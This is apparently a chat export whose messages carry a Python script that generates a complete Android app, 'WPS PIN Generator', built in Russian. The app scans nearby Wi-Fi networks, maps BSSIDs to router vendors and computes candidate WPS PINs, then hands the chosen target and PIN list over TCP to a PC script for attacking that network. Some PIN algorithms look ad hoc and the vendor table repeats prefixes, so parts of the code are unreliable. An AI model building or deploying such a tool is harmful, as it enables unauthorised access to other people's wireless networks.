[15.12.2026 20:30] Муж: import os, sys
try: sys.stdout.reconfigure(encoding='utf-8', errors='replace')
except Exception: pass

BASE = "WpsPinGen"

FILES = {
"settings.gradle": r'''rootProject.name = "WpsPinGen"
include ':app'
''',
"build.gradle": r'''buildscript {
    ext.kotlin_version = '1.9.22'
    repositories { google(); mavenCentral() }
    dependencies {
        classpath 'com.android.tools.build:gradle:8.2.2'
        classpath "org.jetbrains.kotlin:kotlin-gradle-plugin:$kotlin_version"
    }
}
allprojects { repositories { google(); mavenCentral() } }
''',
"gradle.properties": r'''org.gradle.jvmargs=-Xmx2048m
android.useAndroidX=true
kotlin.code.style=official
''',
".github/workflows/build.yml": r'''name: Build APK

on:
  push: { branches: [ main ] }
  workflow_dispatch:

jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-java@v4
        with:
          distribution: temurin
          java-version: '17'
      - uses: android-actions/setup-android@v3
      - uses: gradle/actions/setup-gradle@v3
      - run: gradle wrapper --gradle-version 8.2
      - run: ./gradlew assembleDebug --no-daemon
      - uses: actions/upload-artifact@v4
        with:
          name: app-debug
          path: app/build/outputs/apk/debug/app-debug.apk
''',
"app/build.gradle": r'''plugins {
    id 'com.android.application'
    id 'org.jetbrains.kotlin.android'
}
android {
    namespace 'com.example.wpspingen'
    compileSdk 34
    defaultConfig {
        applicationId "com.example.wpspingen"
        minSdk 26
        targetSdk 34
        versionCode 1
        versionName "1.0"
    }
    buildTypes { release { minifyEnabled false } }
    compileOptions {
        sourceCompatibility JavaVersion.VERSION_17
        targetCompatibility JavaVersion.VERSION_17
    }
    kotlinOptions { jvmTarget = '17' }
}
dependencies {
    implementation 'androidx.core:core-ktx:1.12.0'
    implementation 'androidx.appcompat:appcompat:1.6.1'
    implementation 'androidx.recyclerview:recyclerview:1.3.2'
    implementation 'com.google.android.material:material:1.11.0'
}
''',
"app/src/main/AndroidManifest.xml": r'''<?xml version="1.0" encoding="utf-8"?>
<manifest xmlns:android="http://schemas.android.com/apk/res/android">
    <uses-permission android:name="android.permission.ACCESS_WIFI_STATE" />
    <uses-permission android:name="android.permission.CHANGE_WIFI_STATE" />
    <uses-permission android:name="android.permission.ACCESS_FINE_LOCATION" />
    <uses-permission android:name="android.permission.ACCESS_COARSE_LOCATION" />
    <uses-permission android:name="android.permission.NEARBY_WIFI_DEVICES"
        android:usesPermissionFlags="neverForLocation" />
    <application
        android:allowBackup="true"
        android:label="WPS PIN Generator"
        android:supportsRtl="true"
        android:theme="@style/Theme.AppCompat.DayNight.NoActionBar">
        <activity android:name=".MainActivity" android:exported="true">
            <intent-filter>
                <action android:name="android.intent.action.MAIN" />
                <category android:name="android.intent.category.LAUNCHER" />
            </intent-filter>
        </activity>
    </application>
</manifest>
''',
"app/src/main/java/com/example/wpspingen/WpsCalculator.kt": r'''package com.example.wpspingen

import java.security.MessageDigest

object WpsCalculator {

    fun checksum(pin7: String): Int {
        var sum = 0
        for (i in pin7.indices) sum += pin7[i].digitToInt() * (if (i % 2 == 0) 3 else 1)
        return (10 - (sum % 10)) % 10
    }

    private fun pin8(p7: String) = p7 + checksum(p7)
    private fun pin8Long(v: Long) = pin8((v % 10_000_000L).toString().padStart(7, '0'))

    fun parseMac(bssid: String?): String? {
        if (bssid.isNullOrBlank()) return null
        val mac = bssid.replace(Regex("[^0-9A-Fa-f]"), "").uppercase()
        return if (mac.length == 12) mac else null
    }

    fun oui(mac: String) = mac.take(6)
    fun nic(mac: String) = mac.takeLast(6)
[15.12.2026 20:30] Муж: fun vendorName(mac: String?): String {
        val m = parseMac(mac) ?: return "Неизвестно"
        return when (oui(m)) {
            "F4F26D","C46E1F","54E6FC","B0487A","9C5316","EC086B",
            "50C7BF","A42BB0","B4B024","8CAAB5","98DAC4","14EBB6",
            "84163F","685423","1062EB","E84DD0","1C74D7","2C4D54" -> "TP-Link"
            "00265A","1C7EE5","84C9B2","C8D3A3","14D64D","B8A386",
            "00179A","F07D68","A0AB1B","1CBDB9","744401","E46F13" -> "D-Link"
            "00172A","00305E","080030","EC1A59","944452","B4750E",
            "C0560A","30234F","B44BD9" -> "Belkin"
            "001349","00A0C5","58D56E","C0D285","9CB2FE","5C4CA9",
            "F4E3FB","00E04C" -> "Zyxel"
            "00146C","00224B","001B2F","20E52A","2C3033","4F36B9",
            "744401","A021B7","C03F0E","E04136" -> "Netgear"
            "00266C","107B44","1C872C","2C56DC","305A3A","382C4A",
            "50465D","54A050","703A51","74D02B","90E6BA","AC220B",
            "B06EBF","BCEE7B","D850E6","E03F49","F46D04" -> "Asus"
            "001E10","00464B","009ACD","04BD70","0C37DC","0C96BF",
            "10C61F","18C58A","1C8E5C","20F3A3","24DB48","286ED4",
            "2C9D1E","30D17E","34DBED","38B1DB","3CB872","40CB15",
            "487B6B","4C8BEF","508F4C","549F13","5C4CEB","60DE44",
            "64136C","682E76","6C8D37","70727B","742F68","7C1CF1",
            "803012","84478D","885FDA","8C34FD","9065F4","948352",
            "9C37F4","A0806F","A824ED","AC853D","B4430D","B8343B",
            "BC4760","C4072F","C8D15E","D065CA","D46AA8","D8C771",
            "DC094C","E0191D","E0247F","E42B34","ECC38A",
            "F46985","F48E92","F4559C","F4C714","FC4DD4" -> "Huawei"
            "002392","0026CE","00904C","08863B","2CB05D","349F27",
            "3C9872","4C17EB","5465DE","5C4D94","642737","78942B",
            "9C1C12","A43D78","BC1401","C06030","CCC2E2","DCCF96",
            "E83935","F44D30","FC7516" -> "Arcadyan/Vodafone"
            "00265F","0019BE","002618","00301B","109ADD","2C27D7",
            "5C33A6","6466B3","88DC96","9CD643","A08CCA",
            "C89347","D46713","D86C63" -> "TrendNet/Ralink"
            "001EBB","087A4C","10BD18","1872D4","1C8779",
            "28ED6B","2C955F","2CF05E","343759","3C43D6","405586",
            "4CB740","5008C1","545F5E","5C8095","6416F0","687575",
            "6C2535","6CE87B","7039F7","742761","747548","80B686",
            "84742A","88C3CE","900F0F","900785","940066","98F5B4",
            "9C6260","A022AF","A046FB","A860B6","B4A5EF",
            "BC4760","C8B1CD","D0154A","D4EE07","D87495","DC028E",
            "E0231A","E0C6BA","EC9A74","F001F1","F44C7F","F468B7" -> "ZTE"
            "002269","2C9EFC" -> "Comtrend"
            else -> "Неизвестно"
        }
    }

    private fun algoNic(mac: String): List<String> {
        val n = nic(mac).toLong(16)
        val p7 = (n % 10_000_000L).toString().padStart(7, '0')
        val p7r = p7.reversed()
        return listOf(pin8(p7), pin8(p7r))
    }

    private fun algoZhao(mac: String): List<String> {
        val n = nic(mac).toLong(16) xor 0x55AA55L
        return listOf(pin8Long(n))
    }

    private fun algoBelkin(mac: String): List<String> {
        val hi = mac.substring(0, 8).toLong(16)
        val pin7 = (hi % 10_000_000L).toString().padStart(7, '0')
        return listOf(pin8(pin7))
    }

    private fun algoDlink(mac: String): List<String> {
        val bytes = (0 until 6).map { mac.substring(it * 2, it * 2 + 2).toInt(16) }
        val b3 = bytes[3] xor 0x55
        val b4 = bytes[4] xor 0x55
        val b5 = bytes[5] xor 0x55
        val pin7 = "%02d%02d%03d".format(b3, b4, b5).take(7).padStart(7, '0')
        return listOf(pin8(pin7))
    }

    private fun algoZyxel(mac: String): List<String> {
        val n = nic(mac).toLong(16)
        val ouiPart = oui(mac).toLong(16) % 100L
        val combined = (ouiPart * 100_000L + n % 100_000L)
        return listOf(pin8Long(combined))
    }
[15.12.2026 20:30] Муж: private fun algoArcadyan(mac: String): List<String> {
        val bytes = ByteArray(6) { mac.substring(it * 2, it * 2 + 2).toInt(16).toByte() }
        val md5 = MessageDigest.getInstance("MD5").digest(bytes)
        val v = ((md5[0].toLong() and 0xFF shl 24) or
                (md5[1].toLong() and 0xFF shl 16) or
                (md5[2].toLong() and 0xFF shl 8) or
                (md5[3].toLong() and 0xFF)) and 0xFFFFFFFFL
        return listOf(pin8Long(v))
    }

    private fun algoRalink(mac: String): List<String> {
        val bytes = (0 until 6).map { mac.substring(it * 2, it * 2 + 2).toInt(16) }
        val sum = (bytes[3] + bytes[4] + bytes[5]) * bytes[2]
        return listOf(pin8Long(sum.toLong()))
    }

    private fun algoBssidXor(mac: String): List<String> {
        val n = nic(mac).toLong(16)
        val xored = n xor (n shr 4)
        return listOf(pin8Long(xored))
    }

    private fun algoComtrend(mac: String): List<String> {
        val bytes = (0 until 6).map { mac.substring(it * 2, it * 2 + 2).toInt(16) }
        val v = (bytes[2] shl 16) or (bytes[3] shl 8) or bytes[4]
        return listOf(pin8Long(v.toLong()))
    }

    private fun algoTechnicolor(mac: String): List<String> {
        val n = nic(mac).toLong(16)
        val ouiVal = oui(mac).toLong(16)
        val mixed = (ouiVal xor n) % 10_000_000L
        return listOf(pin8Long(mixed))
    }

    private val DEFAULTS = listOf(
        "12345670","00000000","11111111","22222222","33333333",
        "44444444","55555555","66666666","77777777","88888888",
        "99999999","12340000","00001234"
    ).mapNotNull { p ->
        if (p.length == 8) {
            val p7 = p.take(7)
            val expected = p7 + checksum(p7)
            if (expected == p) p else null
        } else null
    }

    fun pinsForBssid(bssid: String?): List<String> {
        val mac = parseMac(bssid) ?: return emptyList()
        val result = LinkedHashSet<String>()

        result.addAll(algoNic(mac))
        result.addAll(algoZhao(mac))
        result.addAll(algoBssidXor(mac))

        val vendor = vendorName(bssid)
        when {
            vendor.contains("Belkin") -> result.addAll(algoBelkin(mac))
            vendor.contains("D-Link") -> {
                result.addAll(algoDlink(mac))
                result.addAll(algoZhao(mac))
            }
            vendor.contains("Zyxel") -> result.addAll(algoZyxel(mac))
            vendor.contains("Arcadyan") -> result.addAll(algoArcadyan(mac))
            vendor.contains("TrendNet") || vendor.contains("Ralink") ->
                result.addAll(algoRalink(mac))
            vendor.contains("Comtrend") -> result.addAll(algoComtrend(mac))
            vendor.contains("TP-Link") || vendor.contains("Huawei") ->
                result.addAll(algoZhao(mac))
            else -> {
                result.addAll(algoBelkin(mac))
                result.addAll(algoDlink(mac))
                result.addAll(algoZyxel(mac))
                result.addAll(algoArcadyan(mac))
                result.addAll(algoRalink(mac))
                result.addAll(algoComtrend(mac))
                result.addAll(algoTechnicolor(mac))
            }
        }

        result.addAll(DEFAULTS)
        return result.toList()
    }
}
''',
"app/src/main/java/com/example/wpspingen/WpsServer.kt": r'''package com.example.wpspingen

import android.content.Context
import android.net.wifi.WifiManager
import android.os.Build
import android.util.Log
import java.net.ServerSocket
import kotlin.concurrent.thread

object WpsServer {
    private const val TAG = "WpsServer"
    private const val PORT = 8888

    private var serverSocket: ServerSocket? = null
    private var running = false
    private var hotspot: WifiManager.LocalOnlyHotspotReservation? = null

    var targetSsid: String = ""
    var targetBssid: String = ""
    var targetPins: List<String> = emptyList()
[15.12.2026 20:30] Муж: fun start(context: Context, onReady: (ssid: String, pass: String) -> Unit, onError: (String) -> Unit) {
        stop()
        val wifi = context.applicationContext.getSystemService(Context.WIFI_SERVICE) as WifiManager
        if (!wifi.isWifiEnabled) { onError("Wi-Fi выключен. Включите и повторите."); return }
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.O) { onError("Требуется Android 8.0+"); return }
        try {
            wifi.startLocalOnlyHotspot(
                object : WifiManager.LocalOnlyHotspotCallback() {
                    override fun onStarted(reservation: WifiManager.LocalOnlyHotspotReservation) {
                        hotspot = reservation
                        val cfg = reservation.wifiConfiguration
                        val ssid = cfg?.SSID ?: "?"
                        val pass = cfg?.preSharedKey ?: "?"
                        Log.d(TAG, "Hotspot: $ssid / $pass")
                        startTcp()
                        onReady(ssid, pass)
                    }
                    override fun onStopped() { Log.d(TAG, "Hotspot stopped") }
                    override fun onFailed(reason: Int) {
                        Log.e(TAG, "Hotspot failed: $reason")
                        onError("Не удалось создать точку доступа (код $reason)")
                    }
                }, null
            )
        } catch (e: Exception) {
            onError("Ошибка запуска хотспота: ${e.message}")
        }
    }

    fun stop() {
        running = false
        try { serverSocket?.close() } catch (_: Exception) {}
        serverSocket = null
        try { hotspot?.close() } catch (_: Exception) {}
        hotspot = null
    }

    private fun startTcp() {
        if (running) return
        running = true
        thread(name = "wps-tcp") {
            try {
                serverSocket = ServerSocket(PORT)
                Log.d(TAG, "TCP server on $PORT")
                while (running) {
                    val client = serverSocket?.accept() ?: break
                    try {
                        val reader = client.getInputStream().bufferedReader()
                        val req = reader.readLine()?.trim() ?: ""
                        val payload = if (req.startsWith("TARGET:")) {
                            val want = req.removePrefix("TARGET:").trim().lowercase()
                            if (targetBssid.lowercase() == want)
                                "$targetSsid|$targetBssid|${targetPins.joinToString(",")}"
                            else "ERROR:NOT_FOUND"
                        } else {
                            "$targetSsid|$targetBssid|${targetPins.joinToString(",")}"
                        }
                        client.getOutputStream().write((payload + "\n").toByteArray())
                        client.getOutputStream().flush()
                    } catch (e: Exception) {
                        Log.e(TAG, "Client error: ${e.message}")
                    } finally {
                        try { client.close() } catch (_: Exception) {}
                    }
                }
            } catch (e: Exception) {
                if (running) Log.e(TAG, "Server error: ${e.message}")
            }
        }
    }
}
''',
"app/src/main/java/com/example/wpspingen/NetworkAdapter.kt": r'''package com.example.wpspingen

import android.content.ClipData
import android.content.ClipboardManager
import android.content.Context
import android.view.LayoutInflater
import android.view.View
import android.view.ViewGroup
import android.widget.LinearLayout
import android.widget.TextView
import android.widget.Toast
import androidx.recyclerview.widget.RecyclerView

data class WifiItem(
    val ssid: String,
    val bssid: String,
    val level: Int,
    val frequency: Int,
    val pins: List<String>
)

class NetworkAdapter(
    private var items: List<WifiItem>,
    private val onPick: (WifiItem) -> Unit
) : RecyclerView.Adapter<NetworkAdapter.VH>() {

    fun update(newItems: List<WifiItem>) {
        items = newItems
        notifyDataSetChanged()
    }
[15.12.2026 20:30] Муж: override fun onCreateViewHolder(parent: ViewGroup, viewType: Int): VH {
        val v = LayoutInflater.from(parent.context)
            .inflate(R.layout.item_network, parent, false)
        return VH(v)
    }

    override fun onBindViewHolder(holder: VH, position: Int) {
        val item = items[position]
        val ctx = holder.itemView.context

        holder.ssid.text = if (item.ssid.isBlank()) "<скрытая сеть>" else item.ssid

        val signalBar = when {
            item.level >= -55 -> "▂▄▆█"
            item.level >= -65 -> "▂▄▆·"
            item.level >= -75 -> "▂▄··"
            else              -> "▂···"
        }
        holder.bssid.text = "$signalBar  ${item.bssid}  ·  ${item.frequency} MHz  ·  ${item.level} dBm"

        val vendor = WpsCalculator.vendorName(item.bssid)
        holder.vendor.text = vendor
        holder.vendor.visibility = View.VISIBLE

        holder.pinsContainer.removeAllViews()
        for (pin in item.pins) {
            val tv = TextView(ctx).apply {
                text = pin
                textSize = 15f
                setPadding(12, 14, 12, 14)
                setTextColor(0xFF8AB4FF.toInt())
                typeface = android.graphics.Typeface.MONOSPACE
                setOnClickListener { onPick(item) }
                setOnLongClickListener {
                    val cm = ctx.getSystemService(Context.CLIPBOARD_SERVICE) as ClipboardManager
                    cm.setPrimaryClip(ClipData.newPlainText("WPS PIN", pin))
                    Toast.makeText(ctx, "PIN $pin скопирован", Toast.LENGTH_SHORT).show()
                    true
                }
            }
            holder.pinsContainer.addView(tv)
        }

        holder.itemView.setOnClickListener { onPick(item) }
    }

    override fun getItemCount() = items.size

    class VH(v: View) : RecyclerView.ViewHolder(v) {
        val ssid: TextView = v.findViewById(R.id.tvSsid)
        val bssid: TextView = v.findViewById(R.id.tvBssid)
        val vendor: TextView = v.findViewById(R.id.tvVendor)
        val pinsContainer: LinearLayout = v.findViewById(R.id.pinsContainer)
    }
}
''',
"app/src/main/java/com/example/wpspingen/MainActivity.kt": r'''package com.example.wpspingen

import android.Manifest
import android.content.Context
import android.content.pm.PackageManager
import android.net.wifi.WifiManager
import android.os.Bundle
import android.widget.Button
import android.widget.TextView
import androidx.appcompat.app.AlertDialog
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat
import androidx.recyclerview.widget.LinearLayoutManager
import androidx.recyclerview.widget.RecyclerView

class MainActivity : AppCompatActivity() {

    private lateinit var wifi: WifiManager
    private lateinit var adapter: NetworkAdapter
    private lateinit var statusText: TextView
    private lateinit var recycler: RecyclerView
    private lateinit var scanBtn: Button
    private lateinit var stopBtn: Button

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)

        wifi = applicationContext.getSystemService(Context.WIFI_SERVICE) as WifiManager
        statusText = findViewById(R.id.tvStatus)
        recycler = findViewById(R.id.recycler)
        scanBtn = findViewById(R.id.btnScan)
        stopBtn = findViewById(R.id.btnStop)

        recycler.layoutManager = LinearLayoutManager(this)
        adapter = NetworkAdapter(emptyList()) { picked -> confirmStart(picked) }
        recycler.adapter = adapter

        scanBtn.setOnClickListener { if (hasPerms()) scan() else requestPerms() }
        stopBtn.setOnClickListener {
            WpsServer.stop()
            statusText.text = "Сервер остановлен"
        }

        if (hasPerms()) scan() else requestPerms()
    }
[15.12.2026 20:30] Муж: private fun hasPerms(): Boolean {
        val fine = ContextCompat.checkSelfPermission(this, Manifest.permission.ACCESS_FINE_LOCATION) ==
                PackageManager.PERMISSION_GRANTED
        val nearby = if (android.os.Build.VERSION.SDK_INT >= 33) {
            ContextCompat.checkSelfPermission(this, Manifest.permission.NEARBY_WIFI_DEVICES) ==
                    PackageManager.PERMISSION_GRANTED
        } else true
        return fine && nearby
    }

    private fun requestPerms() {
        val perms = mutableListOf(Manifest.permission.ACCESS_FINE_LOCATION)
        if (android.os.Build.VERSION.SDK_INT >= 33) perms.add(Manifest.permission.NEARBY_WIFI_DEVICES)
        ActivityCompat.requestPermissions(this, perms.toTypedArray(), REQ)
    }

    override fun onRequestPermissionsResult(code: Int, p: Array<out String>, g: IntArray) {
        super.onRequestPermissionsResult(code, p, g)
        if (code == REQ) {
            if (hasPerms()) scan() else statusText.text = "Нет разрешений — сканирование недоступно."
        }
    }

    @Suppress("DEPRECATION")
    private fun scan() {
        if (!wifi.isWifiEnabled) { statusText.text = "Wi-Fi выключен."; return }
        statusText.text = "Сканирование..."
        wifi.startScan()
        recycler.postDelayed({
            val items = wifi.scanResults
                .groupBy { it.BSSID }
                .map { (bssid, list) ->
                    val b = list.maxByOrNull { it.level }!!
                    WifiItem(
                        ssid = b.SSID ?: "",
                        bssid = bssid ?: "",
                        level = b.level,
                        frequency = b.frequency,
                        pins = WpsCalculator.pinsForBssid(bssid)
                    )
                }
                .filter { it.bssid.isNotBlank() }
                .sortedByDescending { it.level }
            adapter.update(items)
            statusText.text = "Найдено: ${items.size}. Нажмите на сеть → включится точка доступа."
        }, 2000)
    }

    private fun confirmStart(item: WifiItem) {
        AlertDialog.Builder(this)
            .setTitle("Запустить сервер?")
            .setMessage("Цель: ${item.ssid}\nBSSID: ${item.bssid}\n\nПК должен будет подключиться к точке доступа телефона. После этого запустите скрипт на ПК.")
            .setPositiveButton("Да") { _, _ -> startServerFor(item) }
            .setNegativeButton("Отмена", null)
            .show()
    }

    private fun startServerFor(item: WifiItem) {
        WpsServer.targetSsid = item.ssid
        WpsServer.targetBssid = item.bssid
        WpsServer.targetPins = item.pins
        statusText.text = "Запуск точки доступа..."
        WpsServer.start(
            this,
            onReady = { ssid, pass ->
                runOnUiThread {
                    statusText.text = "✅ Точка доступа активна\nSSID: $ssid\nПароль: $pass\n\nПодключите ПК к этой сети и запустите python-скрипт"
                }
            },
            onError = { msg -> runOnUiThread { statusText.text = "❌ $msg" } }
        )
    }

    override fun onDestroy() {
        super.onDestroy()
        WpsServer.stop()
    }

    companion object { private const val REQ = 1001 }
}
''',
"app/src/main/res/layout/activity_main.xml": r'''<?xml version="1.0" encoding="utf-8"?>
<LinearLayout xmlns:android="http://schemas.android.com/apk/res/android"
    android:orientation="vertical"
    android:background="#0F1220"
    android:padding="16dp"
    android:layout_width="match_parent"
    android:layout_height="match_parent">
    <TextView
        android:text="WPS PIN Generator"
        android:textColor="#8AB4FF"
        android:textSize="22sp"
        android:textStyle="bold"
        android:layout_width="wrap_content"
        android:layout_height="wrap_content" />
[15.12.2026 20:30] Муж: <TextView
        android:id="@+id/tvStatus"
        android:text="Готов"
        android:textColor="#8890A8"
        android:textSize="13sp"
        android:layout_marginTop="4dp"
        android:layout_marginBottom="10dp"
        android:layout_width="match_parent"
        android:layout_height="wrap_content" />
    <LinearLayout
        android:orientation="horizontal"
        android:layout_width="match_parent"
        android:layout_height="wrap_content">
        <Button
            android:id="@+id/btnScan"
            android:text="Сканировать"
            android:layout_weight="1"
            android:layout_width="0dp"
            android:layout_height="wrap_content" />
        <Button
            android:id="@+id/btnStop"
            android:text="Стоп"
            android:layout_weight="1"
            android:layout_width="0dp"
            android:layout_height="wrap_content" />
    </LinearLayout>
    <androidx.recyclerview.widget.RecyclerView
        android:id="@+id/recycler"
        android:layout_marginTop="10dp"
        android:layout_width="match_parent"
        android:layout_height="0dp"
        android:layout_weight="1" />
</LinearLayout>
''',
"app/src/main/res/layout/item_network.xml": r'''<?xml version="1.0" encoding="utf-8"?>
<LinearLayout xmlns:android="http://schemas.android.com/apk/res/android"
    android:orientation="vertical"
    android:background="#1A1E30"
    android:padding="14dp"
    android:layout_marginBottom="10dp"
    android:layout_width="match_parent"
    android:layout_height="wrap_content">

    <TextView
        android:id="@+id/tvSsid"
        android:textColor="#E6E8F0"
        android:textSize="16sp"
        android:textStyle="bold"
        android:layout_width="match_parent"
        android:layout_height="wrap_content" />

    <TextView
        android:id="@+id/tvVendor"
        android:textColor="#5E9DFF"
        android:textSize="11sp"
        android:layout_marginTop="2dp"
        android:layout_width="match_parent"
        android:layout_height="wrap_content" />

    <TextView
        android:id="@+id/tvBssid"
        android:textColor="#8890A8"
        android:textSize="12sp"
        android:fontFamily="monospace"
        android:layout_marginTop="2dp"
        android:layout_width="match_parent"
        android:layout_height="wrap_content" />

    <View
        android:layout_width="match_parent"
        android:layout_height="1dp"
        android:background="#2A2E44"
        android:layout_marginTop="8dp"
        android:layout_marginBottom="2dp" />

    <LinearLayout
        android:id="@+id/pinsContainer"
        android:orientation="vertical"
        android:layout_marginTop="4dp"
        android:layout_width="match_parent"
        android:layout_height="wrap_content" />

    <TextView
        android:text="Нажмите PIN: запуск · Удержите: скопировать"
        android:textColor="#444A66"
        android:textSize="10sp"
        android:layout_marginTop="6dp"
        android:layout_width="match_parent"
        android:layout_height="wrap_content" />
</LinearLayout>
''',
"app/src/main/res/values/strings.xml": r'''<?xml version="1.0" encoding="utf-8"?>
<resources>
    <string name="app_name">WPS PIN Generator</string>
</resources>
''',
}

for rel_path, content in FILES.items():
    full_path = os.path.join(BASE, rel_path)
    os.makedirs(os.path.dirname(full_path), exist_ok=True)
    with open(full_path, "w", encoding="utf-8", newline="\n") as f:
        f.write(content)
    print(f"  [ok] {rel_path}")

print(f"\nГотово. Проект в: {os.path.abspath(BASE)}")
